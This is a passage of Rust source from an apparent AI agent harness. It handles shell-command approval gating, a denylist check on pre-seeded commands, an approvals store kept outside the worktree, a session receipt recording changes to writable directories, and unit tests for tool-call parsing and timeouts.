            }
        },
        Some(_) => return Err(format!("`{LIMITS}` is not a table")),
    };
    // The top-level key (#569), leniently, before `[limits]`.
    let max_steps = crate::drive::regimen::top_level_max_steps(regimen).or(in_limits);
    let approval_policy = match regimen.get(APPROVAL_POLICY) {
        None => None,
        Some(regimen::Value::String(text)) => Some(text.clone()),
        Some(_) => return Err(format!("`{APPROVAL_POLICY}` is not a string")),
    };
    let approvals_off = match regimen.get(APPROVAL) {
        None => false,
        Some(regimen::Value::String(state)) if state == "none" => true,
        Some(_) => {
            return Err(format!(
                "`{APPROVAL}` takes one value, \"none\" (approvals off); leave it out for the \
                 gate"
            ));
        }
    };
    let text_fallback = match regimen.get(TOOL_CALL_TEXT_FALLBACK) {
        None => false,
        Some(regimen::Value::String(state)) if state == "off" => false,
        Some(regimen::Value::String(state)) if state == "on" => true,
        Some(_) => {
            return Err(format!(
                "`{TOOL_CALL_TEXT_FALLBACK}` takes \"off\" (the default) or \"on\""
            ));
        }
    };
    // A call hook's lever with a value it does not take is refused at start.
    super::call_hook::check(regimen)?;
    let Some(value) = regimen.get(ALLOWED_COMMANDS) else {
        // Approvals off runs commands with no allow set to seed.
        return Ok(approvals_off.then(|| Declared {
            allowed_commands: Vec::new(),
            max_steps,
            approval_policy,
            approvals_off,
            text_fallback,
            output_cap,
            surface,
            background: true,
            timeout_ms: bash_timeout_ms(regimen),
        }));
    };
    let regimen::Value::Array(items) = value else {
        return Err(format!("`{ALLOWED_COMMANDS}` is not a list"));
    };
    let mut allowed_commands = Vec::with_capacity(items.len());
    for item in items {
        match item {
            regimen::Value::String(text) if !text.is_empty() => allowed_commands.push(text.clone()),
            _ => {
                return Err(format!(
                    "`{ALLOWED_COMMANDS}` holds something that is not a non-empty string"
                ));
            }
        }
    }
    Ok(Some(Declared {
        allowed_commands,
        max_steps,
        approval_policy,
        approvals_off,
        text_fallback,
        output_cap,
        surface,
        background: true,
        timeout_ms: bash_timeout_ms(regimen),
    }))
}

/// The pre-seeded entries `commands` declare: each line's segments, by shape
/// (#29 5981447912: the allow set is a receipt, and `allowed_commands` is a
/// pre-seeded session set).
///
/// # Errors
///
/// A line the denylist refuses, or one with a segment no standing approval
/// could cover.
pub fn preseeded(commands: &[String], gate: &Gate) -> Result<Vec<Entry>, String> {
    let mut out: Vec<Entry> = Vec::new();
    for command in commands {
        let judged = shell_gate::judge_argv(&argv_of(command), &gate.denylist);
        if let Some(entry) = judged.refused_by() {
            return Err(format!(
                "`{ALLOWED_COMMANDS}` names `{command}`, which the denylist refuses (`{entry}`)"
            ));
        }
        let digests = Digests::of(command, &judged.segments, &gate.worktree, gate.npm_env);
        for segment in &judged.segments {
            let Some(shape) = &segment.shape else {
                return Err(format!(
                    "`{ALLOWED_COMMANDS}` names `{command}`, which no standing approval can \
                     cover (a segment with no shape)"
                ));
            };
            let Some(wanted) = digests.wanted(shape) else {
                return Err(format!(
                    "`{ALLOWED_COMMANDS}` names `{command}`, whose `npm run` script cannot be named"
                ));
            };
            for digest in wanted {
                if !out.iter().any(|e| e.shape == *shape && e.digest == digest) {
                    out.push(Entry {
                        shape: shape.clone(),
                        digest,
                        scope: Scope::Preseeded,
                        origin: Origin::Regimen,
                        decided_at: None,
                        why: None,
                        approved_unix_ms: None,
                    });
                }
            }
        }
    }
    Ok(out)
}

/// The workspace approvals of one worktree, kept outside it (#298 point 7).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Store {
    path: PathBuf,
}

/// The state directory the drive keeps its approvals under:
/// `$XDG_STATE_HOME`, else `$HOME/.local/state`.
#[must_use]
pub fn state_home() -> Option<PathBuf> {
    std::env::var_os("XDG_STATE_HOME")
        .filter(|dir| !dir.is_empty())
        .map(PathBuf::from)
        .or_else(|| {
            std::env::var_os("HOME")
                .filter(|home| !home.is_empty())
                .map(|home| PathBuf::from(home).join(".local").join("state"))
        })
}

impl Store {
    /// Where `worktree`'s approvals are kept under `state_home`:
    /// `discipline/approvals/<sha256 of the canonical worktree path>.toml`.
    #[must_use]
    pub fn path_for(state_home: &Path, worktree: &Path) -> PathBuf {
        let canonical = crate::isolation::policy::canonical_prefix(worktree);
        state_home
            .join("discipline")
            .join("approvals")
            .join(format!(
                "{}.toml",
                sha256_hex(canonical.to_string_lossy().as_bytes())
            ))
    }

    /// The store for `worktree`, and the approvals it already holds.
    ///
    /// # Errors
    ///
    /// The store would lie in the worktree or a directory `policy` declares
    /// writable, where a command could write an approval; or it holds text
    /// that is not a store.
    pub fn open(
        state_home: &Path,
        worktree: &Path,
        policy: &Policy,
    ) -> Result<(Self, Vec<Entry>), String> {
        let path = Self::path_for(state_home, worktree);
        let resolved = crate::isolation::policy::canonical_prefix(&path);
        let writable = std::iter::once(crate::isolation::policy::canonical_prefix(worktree)).chain(
            policy
                .writable
                .iter()
                .map(|dir| crate::isolation::policy::resolved(dir)),
        );
        for dir in writable {
            if resolved.starts_with(&dir) {
                return Err(format!(
                    "the approvals store `{}` lies in `{}`, which a command can write; refusing \
                     to start",
                    path.display(),
                    dir.display()
                ));
            }
        }
        let entries = match std::fs::read_to_string(&path) {
            Ok(text) => read_store(&text).map_err(|why| format!("{}: {why}", path.display()))?,
            Err(why) if why.kind() == std::io::ErrorKind::NotFound => Vec::new(),
            Err(why) => return Err(format!("{} cannot be read: {why}", path.display())),
        };
        Ok((Self { path }, entries))
    }

    /// Where it is.
    #[must_use]
    pub fn path(&self) -> &Path {
        &self.path
    }

    /// Write `entries`, the worktree's workspace approvals, whole: each
    /// kept with the time it was approved, or `now` where it carries none.
    ///
    /// # Errors
    ///
    /// The file could not be written, or an entry holds a character the
    /// store cannot spell.
    pub fn write(&self, entries: &[Entry], now: u64) -> Result<(), String> {
        let mut text = String::from(
            "# discipline's workspace approvals for one worktree (#298 point 7), written by\n\
             # diet-drive. Each table is one approval: its shape, the digest it binds to,\n\
             # its scope, why it prompted and when it was approved.\n",
        );
        for (at, entry) in entries.iter().enumerate() {
            let fields = [
                Some(("program", entry.shape.program.as_str())),
                entry.shape.subcommand.as_deref().map(|s| ("subcommand", s)),
                entry.digest.as_deref().map(|d| ("digest", d)),
                Some(("scope", "workspace")),
                entry.why.as_deref().map(|w| ("why", w)),
            ];
            let _ = write!(text, "\n[approval-{}]\n", at + 1);
            for (key, value) in fields.into_iter().flatten() {
                if value
                    .chars()
                    .any(|c| c == '"' || c == '\\' || c.is_control())
                {
                    return Err(format!(
                        "the approval of `{}` holds a character the store cannot spell",
                        entry.shape
                    ));
                }
                let _ = writeln!(text, "{key} = \"{value}\"");
            }
            let approved = entry.approved_unix_ms.unwrap_or(now);
            let _ = writeln!(text, "approved_unix_ms = {approved}");
        }
        if let Some(dir) = self.path.parent() {
            std::fs::create_dir_all(dir)
                .map_err(|why| format!("{} cannot be made: {why}", dir.display()))?;
        }
        std::fs::write(&self.path, text)
            .map_err(|why| format!("{} cannot be written: {why}", self.path.display()))
    }
}

/// The entries a store's text holds.
fn read_store(text: &str) -> Result<Vec<Entry>, String> {
    let read = regimen::parse(text).map_err(|why| format!("not a store: {why:?}"))?;
    let mut out = Vec::new();
    for (_, table) in read.iter() {
        let regimen::Value::Table(fields) = table else {
            return Err("a key outside an approval's table".to_owned());
        };
        let text = |key: &str| match fields.get(key) {
            Some(regimen::Value::String(value)) => Some(value.clone()),
            _ => None,
        };
        let program = text("program").ok_or("an approval with no program")?;
        out.push(Entry {
            shape: Shape {
                program,
                subcommand: text("subcommand"),
            },
            digest: text("digest"),
            scope: Scope::Workspace,
            origin: Origin::Store,
            // Decided before this session opened: the earliest moment on
            // its clock.
            decided_at: Some(0),
            why: text("why").or_else(|| Some("not_approved".to_owned())),
            approved_unix_ms: match fields.get("approved_unix_ms") {
                Some(regimen::Value::Integer(ms)) => u64::try_from(*ms).ok(),
                _ => None,
            },
        });
    }
    Ok(out)
}

/// The decisions an operator made, by scope, and the calls declined.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Counts {
    /// `once` decisions.
    pub once: u64,
    /// `session` decisions.
    pub session: u64,
    /// `workspace` decisions.
    pub workspace: u64,
    /// Pre-seeded entries.
    pub preseeded: u64,
    /// Prompts declined.
    pub declined: u64,
}

/// What each writable directory holding no repository held at the
/// session's start (#830): every file under it, by its path relative to the
/// directory, with its length and modification time -- what
/// [`reference_modified`] compares it with at the end. A directory too large
/// to list, or unreadable, has none, and is reported as not judged.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Baseline(BTreeMap<String, Option<Listing>>);

/// A directory's files: each relative path, its length and its mtime.
type Listing = BTreeMap<String, (u64, Option<std::time::SystemTime>)>;

/// The most files a baseline lists before it gives up on a directory.
const BASELINE_FILES: usize = 200_000;

/// How deep under a writable directory a repository is looked for.
const REPOSITORY_DEPTH: usize = 3;

/// The baseline of `policy`'s writable directories (#830), taken when the
/// session opens: a listing of each that is no repository and holds none.
#[must_use]
pub fn reference_baseline(policy: &Policy) -> Baseline {
    Baseline(
        policy
            .writable
            .iter()
            // The session's own TMPDIR is scratch, not a reference.
            .filter(|dir| policy.tmpdir.as_ref() != Some(*dir))
            .filter_map(|dir| {
                let path = crate::isolation::policy::home_expanded(dir);
                (path.is_dir() && repositories(&path).is_empty())
                    .then(|| (dir.clone(), listing(&path)))
            })
            .collect(),
    )
}

/// The git repositories at or under `path`, at most [`REPOSITORY_DEPTH`]
/// directories down, in path order; none is looked into.
fn repositories(path: &Path) -> Vec<PathBuf> {
    fn walk(dir: &Path, depth: usize, out: &mut Vec<PathBuf>) {
        if dir.join(".git").exists() {
            out.push(dir.to_path_buf());
            return;
        }
        if depth == 0 {
            return;
        }
        let Ok(entries) = std::fs::read_dir(dir) else {
            return;
        };
        let mut children: Vec<PathBuf> = entries
            .filter_map(Result::ok)
            .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_dir()))
            .map(|entry| entry.path())
            .filter(|child| child.file_name().is_some_and(|name| name != "node_modules"))
            .collect();
        children.sort();
        for child in children {
            walk(&child, depth - 1, out);
        }
    }
    let mut out = Vec::new();
    walk(path, REPOSITORY_DEPTH, &mut out);
    out
}

/// Every file under `path`, or `None` past [`BASELINE_FILES`] or when it
/// cannot be read.
fn listing(path: &Path) -> Option<Listing> {
    let mut out = Listing::new();
    let mut pending = vec![path.to_path_buf()];
    while let Some(dir) = pending.pop() {
        for entry in std::fs::read_dir(&dir).ok()?.filter_map(Result::ok) {
            let kind = entry.file_type().ok()?;
            let at = entry.path();
            if kind.is_dir() {
                pending.push(at);
            } else {
                let meta = entry.metadata().ok()?;
                let relative = at.strip_prefix(path).ok()?.to_string_lossy().into_owned();
                out.insert(relative, (meta.len(), meta.modified().ok()));
                if out.len() > BASELINE_FILES {
                    return None;
                }
            }
        }
    }
    Some(out)
}

/// `git status --porcelain` in `repo`, with git's programs off.
fn porcelain(repo: &Path) -> String {
    let mut command = Command::new("git");
    command.env_clear();
    for key in ["PATH", "HOME"] {
        if let Some(value) = std::env::var_os(key) {
            command.env(key, value);
        }
    }
    let status = command
        .args(GIT_FREE_CONFIG)
        .args(["status", "--porcelain"])
        .current_dir(repo)
        .stdin(Stdio::null())
        .output();
    match status {
        Ok(output) if output.status.success() => {
            String::from_utf8_lossy(&output.stdout).into_owned()
        }
        Ok(output) => format!(
            "git status failed: {}",
            String::from_utf8_lossy(&output.stderr).trim_end()
        ),
        Err(why) => format!("git status could not run: {why}"),
    }
}

/// `then` against `now`, in git's porcelain letters: each file deleted
/// (` D`), then modified (` M`), then added (`??`), in path order.
fn compared(then: &Listing, now: &Listing) -> String {
    let mut out = String::new();
    for path in then.keys().filter(|path| !now.contains_key(*path)) {
        let _ = writeln!(out, " D {path}");
    }
    for (path, was) in then {
        if now.get(path).is_some_and(|is| is != was) {
            let _ = writeln!(out, " M {path}");
        }
    }
    for path in now.keys().filter(|path| !then.contains_key(*path)) {
        let _ = writeln!(out, "?? {path}");
    }
    out
}

/// What became of each of `policy`'s writable directories (#301
/// 5981929426; #830), keyed as the regimen wrote it:
/// - a git checkout: its `git status --porcelain`;
/// - a directory of checkouts (T1's `~/git/reference/Babylon`): each
///   repository under it, keyed `<dir>/<repository>`, with its own status;
/// - a directory holding no repository: its files against `baseline`,
///   their state at the session's start, in the same letters;
/// - one that cannot be judged: `not judged: <why>`, never left out.
#[must_use]
pub fn reference_modified(policy: &Policy, baseline: &Baseline) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    for dir in &policy.writable {
        // The session's own TMPDIR is scratch, named on its own.
        if policy.tmpdir.as_ref() == Some(dir) {
            continue;
        }
        let path = crate::isolation::policy::home_expanded(dir);
        if !path.is_dir() {
            out.insert(dir.clone(), "not judged: no such directory".to_owned());
            continue;
        }
        let found = repositories(&path);
        if found.as_slice() == [path.clone()] {
            out.insert(dir.clone(), porcelain(&path));
            continue;
        }
        if !found.is_empty() {
            for repo in found {
                let under = repo
                    .strip_prefix(&path)
                    .unwrap_or(&repo)
                    .to_string_lossy()
                    .into_owned();
                out.insert(
                    format!("{}/{under}", dir.trim_end_matches('/')),
                    porcelain(&repo),
                );
            }
            continue;
        }
        let said = match (baseline.0.get(dir), listing(&path)) {
            (Some(Some(then)), Some(now)) => compared(then, &now),
            (Some(None), _) | (_, None) => {
                format!("not judged: more than {BASELINE_FILES} files, or unreadable")
            }
            (None, _) => "not judged: no record of it at the session's start".to_owned(),
        };
        out.insert(dir.clone(), said);
    }
    out
}

/// The session's receipt (#298 point 9; #29 5981447912): the final allow
/// set with each entry's scope and origin, the denylist's digest, the
/// decisions by scope, the regimen's stance, what dependencies' lifecycle
/// scripts were, the environment a command received, and what became of
/// each writable reference checkout.
#[must_use]
pub fn receipt(
    allowed: &[Entry],
    counts: Counts,
    approval_policy: Option<&str>,
    policy: &Policy,
    reference: &BTreeMap<String, String>,
) -> Value {
    let text = |s: &str| Value::String(s.to_owned());
    let count = |n: u64| Value::Integer(i64::try_from(n).unwrap_or(i64::MAX));
    let allow = allowed
        .iter()
        .map(|entry| {
            let mut fields = BTreeMap::from([
                ("shape".to_owned(), text(&entry.shape.to_string())),
                ("scope".to_owned(), text(scope_tag(entry.scope).tag())),
                ("origin".to_owned(), text(entry.origin.tag())),
            ]);
            if let Some(digest) = &entry.digest {
                fields.insert("digest".to_owned(), text(digest));
            }
            Value::Object(fields)
        })
        .collect();
    let mut fields = BTreeMap::from([
        ("allow".to_owned(), Value::Array(allow)),
        (
            "denylist_sha256".to_owned(),
            text(&shell_gate::denylist_digest()),
        ),
        (
            "approvals".to_owned(),
            Value::Object(BTreeMap::from([
                ("once".to_owned(), count(counts.once)),
                ("session".to_owned(), count(counts.session)),
                ("workspace".to_owned(), count(counts.workspace)),
                ("preseeded".to_owned(), count(counts.preseeded)),
                ("declined".to_owned(), count(counts.declined)),
            ])),
        ),
        ("lifecycle_scripts".to_owned(), text(LIFECYCLE_SCRIPTS)),
        (
            "env_passthrough".to_owned(),
            Value::Array(policy.environment.iter().map(|name| text(name)).collect()),
        ),
        (
            "reference_modified".to_owned(),
            Value::Object(
                reference
                    .iter()
                    .map(|(dir, said)| (dir.clone(), text(said)))
                    .collect(),
            ),
        ),
    ]);
    if let Some(stance) = approval_policy {
        fields.insert(APPROVAL_POLICY.to_owned(), text(stance));
    }
    // The Unix sockets its commands could connect to.
    if !policy.unix_sockets.is_empty() {
        fields.insert(
            "unix_sockets".to_owned(),
            Value::Array(policy.unix_sockets.iter().map(|path| text(path)).collect()),
        );
    }
    // The run's own secrets (#942): how many, and the digest of the sorted
    // list, never the paths, which name the operator's private files.
    if !policy.run_secrets.is_empty() {
        let mut sorted = policy.run_secrets.clone();
        sorted.sort();
        fields.insert(
            "run_secrets".to_owned(),
            Value::Object(BTreeMap::from([
                ("count".to_owned(), count(sorted.len() as u64)),
                (
                    "sha256".to_owned(),
                    text(&crate::digest::sha256_hex(sorted.join("\n").as_bytes())),
                ),
            ])),
        );
    }
    // The session's own TMPDIR, where its commands' scratch went.
    if let Some(tmpdir) = &policy.tmpdir {
        fields.insert("tmpdir".to_owned(), text(tmpdir));
    }
    Value::Object(fields)
}

/// What the loop runs a call under, held by the session for its length.
// Each flag is one of the regimen's own on-or-off switches, as it wrote it.
#[allow(clippy::struct_excessive_bools)]
#[derive(Debug)]
pub struct Tools {
    /// The confinement, opened at start.
    pub confinement: Confinement,
    /// What the writable directories held at start, for the receipt's
    /// `reference_modified` (#830).
    pub baseline: Baseline,
    /// The policy it was opened for.
    pub policy: Policy,
    /// The worktree, absolute: where commands run.
    pub worktree: PathBuf,
    /// The worktree as a call's line records it ([`cwd_label`]).
    pub cwd: String,
    /// The step bound: the `max_steps`-th request's calls do not run.
    pub max_steps: Option<u32>,
    /// Who answers a prompt.
    pub decider: Decider,
    /// The gate.
    pub gate: Gate,
    /// The allow set the session opens with: pre-seeds, then the store's.
    pub allowed: Vec<Entry>,
    /// The workspace store, when the session keeps one.
    pub store: Option<Store>,
    /// The regimen's stance, for the receipt.
    pub approval_policy: Option<String>,
    /// Approvals off (`approval = "none"`): every command runs with no gate
    /// decision and no prompt, under the same confinement.
    pub approvals_off: bool,
    /// Whether a call the model writes as text is recovered when a turn
    /// makes no native call (#560).
    pub text_fallback: bool,
    /// The cap on what the model is shown of a tool's output (#554).
    pub output_cap: OutputCap,
    /// The recording's directory, where a capped output is kept whole;
    /// `None` when the session keeps no recording.
    pub recording: Option<PathBuf>,
    /// The session's read tool, by name, when it offers one: what the cap's
    /// notice tells the model to read the whole output with.
    pub read_tool: Option<String>,
    /// The tools the model is offered (#557).
    pub surface: ToolSurface,
    /// Whether background commands are on (#614): `bash` takes
    /// `is_background`, and `task_stop` is offered.
    pub background: bool,
    /// A call's default timeout, in milliseconds (#613); `None`, none.
    pub timeout_ms: Option<u64>,
    /// The roots the model is shown in place of where it ran: a scenario's
    /// on a canned substrate (`--shown-root`); none, otherwise.
    pub shown_roots: super::shown::ShownRoots,
    /// The call hooks the regimen turned on ([`super::call_hook`]): each
    /// acts just before a `bash`, `edit` or `write` call and on its result.
    pub call_hooks: Vec<Box<dyn super::call_hook::CallHook>>,
}

vocabulary! {
    /// Who answers a prompt.
    Decider {
        /// Nobody: every prompt is declined (the gym, #298 point 9).
        Decline => "decline",
        /// An operator, through `serve`'s `POST /approve` (point 8). The loop
        /// waits, with no timeout.
        Operator => "operator",
    }
}

vocabulary! {
    /// An operator's answer to a prompt.
    Decision {
        /// Run it, this once.
        Once => "once",
        /// Run it, and every call of its shapes this session.
        Session => "session",
        /// Run it, and every call of its shapes in this worktree, kept.
        Workspace => "workspace",
        /// Do not run it.
        Decline => "decline",
    }
}

/// A prompt waiting on the operator: what `/events` shows as `event:
/// waiting` (#298 point 8), in the shape #389 ruled at 5982826097 point 2
/// and #400's surface reads.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Prompt {
    /// The request whose response carried the call.
    pub request: u64,
    /// The turn.
    pub turn: u32,
    /// The call's id, as the model streamed it: what `POST /approve` names.
    pub id: String,
    /// The command line.
    pub command: String,
    /// Where it would run, as its line records it.
    pub cwd: String,
    /// The gate's reading, segment by segment: `text`, `program` and
    /// `subcommand` (its shape, when it has one), `verdict`, and `why` on a
    /// prompting segment only.
    pub segments: Value,
    /// Why it prompted: the first prompting segment's word.
    pub reason: String,
    /// Whether `session` or `workspace` can answer it. Not on the wire.
    pub standing: bool,
}

impl Prompt {
    /// The prompt as one line of JSON: the `waiting` event's data, the keys
    /// ruled at #389 5982826097 and no others -- `request`, `id`,
    /// `command`, `cwd`, `reason`, `segments`.
    #[must_use]
    pub fn render(&self) -> String {
        let mut out = String::new();
        json::render(&self.value(), &mut out);
        out
    }

    /// The same keys as a value: what `GET /state` names as its `approval`
    /// (#756).
    #[must_use]
    pub fn value(&self) -> Value {
        let text = |s: &str| Value::String(s.to_owned());
        Value::Object(BTreeMap::from([
            (
                "request".to_owned(),
                Value::Integer(i64::try_from(self.request).unwrap_or(i64::MAX)),
            ),
            ("id".to_owned(), text(&self.id)),
            ("command".to_owned(), text(&self.command)),
            ("cwd".to_owned(), text(&self.cwd)),
            ("reason".to_owned(), text(&self.reason)),
            ("segments".to_owned(), self.segments.clone()),
        ]))
    }

    /// The `answered` event's data once it is decided: `{request, id}`.
    #[must_use]
    pub fn answered(&self) -> String {
        let value = Value::Object(BTreeMap::from([
            (
                "request".to_owned(),
                Value::Integer(i64::try_from(self.request).unwrap_or(i64::MAX)),
            ),
            ("id".to_owned(), Value::String(self.id.clone())),
        ]));
        let mut out = String::new();
        json::render(&value, &mut out);
        out
    }
}

/// Each segment's own text: the words of the line's simple commands, when
/// the gate read the line into one segment per simple command; else the
/// whole line for each (a wrapper's `sh -c '…'` read into several).
fn segment_texts(command: &str, count: usize) -> Vec<String> {
    let texts: Vec<String> = shell::parse(command)
        .map(|list| {
            list.simple_commands()
                .map(|simple| {
                    simple
                        .words
                        .iter()
                        .map(|word| word.text.as_str())
                        .collect::<Vec<_>>()
                        .join(" ")
                })
                .collect()
        })
        .unwrap_or_default();
    if texts.len() == count {
        texts
    } else {
        vec![command.to_owned(); count]
    }
}

/// The segments as the `waiting` event carries them (#389 5982826097
/// point 2): the gate module's `Shape` -- whole as `shape`, the key the log's
/// approval segments use, and as `program` and `subcommand` -- and
/// `Verdict`, `why` on a prompting segment only.
fn segment_values(judged: &Judged) -> Value {
    let text = |s: &str| Value::String(s.to_owned());
    let segments = &judged.judgement.segments;
    let texts = segment_texts(&judged.command, segments.len());
    Value::Array(
        segments
            .iter()
            .zip(texts)
            .map(|(segment, said)| {
                let mut fields = BTreeMap::from([("text".to_owned(), text(&said))]);
                if let Some(shape) = &segment.shape {
                    // Whole, as the log's approval segments write it and the
                    // surface reads it: what a standing approval would cover.
                    fields.insert("shape".to_owned(), text(&shape.to_string()));
                    fields.insert("program".to_owned(), text(&shape.program));
                    if let Some(sub) = &shape.subcommand {
                        fields.insert("subcommand".to_owned(), text(sub));
                    }
                }
                let verdict = match &segment.verdict {
                    Verdict::Refused(_) => "refused",
                    Verdict::Prompt(why) => {
                        fields.insert("why".to_owned(), text(why_word(why)));
                        "prompt"
                    }
                    Verdict::Free => "free",
                    Verdict::Approved(_) => "approved",
                };
                fields.insert("verdict".to_owned(), text(verdict));
                Value::Object(fields)
            })
            .collect(),
    )
}

/// The prompt `judged` puts to the operator.
#[must_use]
pub fn prompt_of(judged: &Judged, request: u64, turn: u32, call: &str, cwd: &str) -> Prompt {
    Prompt {
        request,
        turn,
        id: call.to_owned(),
        command: judged.command.clone(),
        cwd: cwd.to_owned(),
        segments: segment_values(judged),
        reason: judged.why().unwrap_or("not_approved").to_owned(),
        standing: judged.standing(),
    }
}

#[cfg(test)]
pub(in crate::drive) mod tests {
    use super::*;
    use crate::client::shape::{Role, ToolCall};

    /// A tool that is not there is answered with the three names that are nearest
    /// to it, and first with one that it begins with.
    #[test]
    fn a_tool_that_is_not_there_is_told_the_nearest_names() {
        let tools = ToolSurface::Standard.tools_with(true);
        let near = |name: &str| {
            let told = no_such_tool_text(name, &tools);
            let (_, near) = told.split_once("Did you mean one of: ").expect(name);
            near.to_owned()
        };
        assert_eq!(near("raed"), r#""read", "bash", "grep"?"#);
        assert!(near("task_stopp").starts_with(r#""task_stop", "#));
        // `task_stop` has more of its letters.
        assert!(near("grep_task_stop").starts_with(r#""grep", "task_stop", "#));
        for (one, other, letters) in [
            ("", "", 0),
            ("read", "read", 0),
            ("", "read", 4),
            ("raed", "read", 2),
            ("glob", "globs", 1),
            ("sitting", "kitten", 3),
        ] {
            assert_eq!(letters_between(one, other), letters, "{one}, {other}");
            assert_eq!(letters_between(other, one), letters, "{other}, {one}");
        }
    }

    /// `tool_surface` (#557): absent or `bash`, today's single tool;
    /// `standard`, `bash` and the standard set, with `read` as the read tool
    /// a capped output's notice names; anything else refused.
    #[test]
    fn the_tool_surface_is_bash_or_standard() {
        let read = |text: &str| tool_surface(&regimen::parse(text).expect("a regimen"));
        assert_eq!(read(""), Ok(ToolSurface::Bash));
        assert_eq!(read("tool_surface = \"bash\"\n"), Ok(ToolSurface::Bash));
        assert_eq!(
            read("tool_surface = \"standard\"\n"),
            Ok(ToolSurface::Standard)
        );
        assert!(read("tool_surface = \"everything\"\n").is_err());
        let names = |surface: ToolSurface| -> Vec<String> {
            surface.tools().into_iter().map(|tool| tool.name).collect()
        };
        assert_eq!(names(ToolSurface::Bash), ["bash"]);
        assert_eq!(
            names(ToolSurface::Standard),
            ["bash", "read", "write", "edit", "grep", "glob"]
        );
        assert_eq!(ToolSurface::Bash.read_tool(), None);
        assert_eq!(ToolSurface::Standard.read_tool().as_deref(), Some("read"));
    }

    /// `[tool_output]` (#554): absent, the convention's default cap; `cap =
    /// false`, the output kept whole; limits set by `max_lines` and
    /// `max_bytes`; anything else refused.
    #[test]
    fn the_tool_output_table_reads_as_the_default_cap_keep_or_its_limits() {
        let read = |text: &str| output_cap(&regimen::parse(text).expect("a regimen"));
        assert_eq!(read(""), Ok(OutputCap::DEFAULT));
        assert_eq!(read("[tool_output]\ncap = false\n"), Ok(OutputCap::Keep));
        assert_eq!(
            read("[tool_output]\nmax_lines = 100\n"),
            Ok(OutputCap::Capped {
                max_lines: 100,
                max_bytes: 51_200
            })
        );
        assert_eq!(
            read("[tool_output]\nmax_lines = 10\nmax_bytes = 2048\n"),
            Ok(OutputCap::Capped {
                max_lines: 10,
                max_bytes: 2048
            })
        );
        for refused in [
            "tool_output = 4000\n",
            "[tool_output]\ncap = \"no\"\n",
            "[tool_output]\nmax_lines = 0\n",
            "[tool_output]\nmax_bytes = \"lots\"\n",
        ] {
            assert!(read(refused).is_err(), "{refused}");
        }
    }

    /// A git alias reader that knows none.
    pub(in crate::drive) fn no_aliases(_: &Path, _: &str) -> Option<String> {
        None
    }

    /// A repository with nothing a free read depends on.
    #[allow(clippy::unnecessary_wraps)] // a `RepositoryReader`
    pub(in crate::drive) fn clean_repository(_: &Path) -> Option<Repository> {
        Some(Repository {
            info_attributes: false,
            signing: false,
            branch_sort: false,
        })
    }

    fn gate_in(worktree: &Path) -> Gate {
        Gate {
            aliases: no_aliases,
            repository: clean_repository,
            ..Gate::standard(worktree)
        }
    }

    pub(in crate::drive) fn scratch(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "diet-tool-loop-{name}-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("a scratch dir");
        dir
    }

    #[test]
    fn a_calls_fragments_assemble_in_order_and_its_first_id_and_name_stand() {
        let mut calls = Calls::default();
        calls.piece(0, Some("a"), Some("bash"), "{");
        calls.piece(1, Some("b"), Some("bash"), "{}");
        calls.piece(0, None, None, "\"command\":\"ls\"}");
        assert_eq!(
            calls.into_calls(9, &[]),
            [
                Call {
                    index: 0,
                    id: "a".to_owned(),
                    name: "bash".to_owned(),
                    arguments: "{\"command\":\"ls\"}".to_owned()
                },
                Call {
                    index: 1,
                    id: "b".to_owned(),
                    name: "bash".to_owned(),
                    arguments: "{}".to_owned()
                },
            ]
        );
    }

    /// The first call that comes with an id keeps it. One that comes with
    /// none, or with one that a call in the conversation or before it in the
    /// answer has, gets one of the drive's own, which is free too.
    #[test]
    fn a_call_with_no_id_or_with_one_that_is_taken_is_given_its_own() {
        let ids = |sent: &[Option<&str>], conversation: &[Message]| -> Vec<String> {
            let mut calls = Calls::default();
            for (index, id) in (0..).zip(sent) {
                calls.piece(index, *id, Some(BASH), "{}");
            }
            let calls = calls.into_calls(9, conversation);
            calls.into_iter().map(|call| call.id).collect()
        };
        let sent = [None, Some("a"), Some(""), Some("a"), Some("b")];
        assert_eq!(
            ids(&sent, &[]),
            ["drive-9-0", "a", "drive-9-2", "drive-9-3", "b"]
        );
        let mut said = Message::new(Role::Assistant, String::new());
        said.tool_calls = ["b", "drive-9-0"]
            .map(|id| ToolCall {
                id: id.to_owned(),
                name: BASH.to_owned(),
                arguments: "{}".to_owned(),
            })
            .to_vec();
        assert_eq!(
            ids(&[None, Some("a"), Some("b")], &[said]),
            ["drive-9-0-2", "a", "drive-9-2"]
        );
    }

    #[test]
    fn the_bash_tools_arguments_are_one_command_string_and_nothing_else() {
        assert_eq!(command_of("{\"command\":\"ls\"}"), Some("ls".to_owned()));
        assert_eq!(command_of("{\"command\":1}"), None);
        assert_eq!(command_of("{\"command\":\"ls\",\"x\":1}"), None);
        assert_eq!(command_of("{\"command\":\"ls\""), None);
        assert_eq!(command_of("[\"ls\"]"), None);
    }

    #[test]
    fn the_bash_tool_renders_as_i0_declared_it_with_its_own_words() {
        let mut out = String::new();
        json::render(&bash_tool().schema, &mut out);
        assert_eq!(
            out,
            "{\"properties\":{\"command\":{\"description\":\"Shell command to execute\",\
             \"type\":\"string\"}},\"required\":[\"command\"],\"type\":\"object\"}"
        );
    }

    /// Before #558, `bash` was I0's definition byte for byte, and no
    /// description.
    /// A call's own timeout (#613): none, 0 for no timeout, a whole number
    /// of milliseconds with no upper bound (#931), or refused in Qwen Code's
    /// words.
    #[test]
    fn a_calls_timeout_is_read_or_refused_in_qwens_words() {
        assert_eq!(timeout_of(r#"{"command":"ls"}"#), Ok(CallTimeout::Unset));
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":5000}"#),
            Ok(CallTimeout::After(5000))
        );
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":3600000}"#),
            Ok(CallTimeout::After(3_600_000))
        );
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":0}"#),
            Ok(CallTimeout::Never)
        );
        assert_eq!(CallTimeout::Never.or(Some(120_000)), None);
        assert_eq!(CallTimeout::Unset.or(Some(120_000)), Some(120_000));
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":-1}"#),
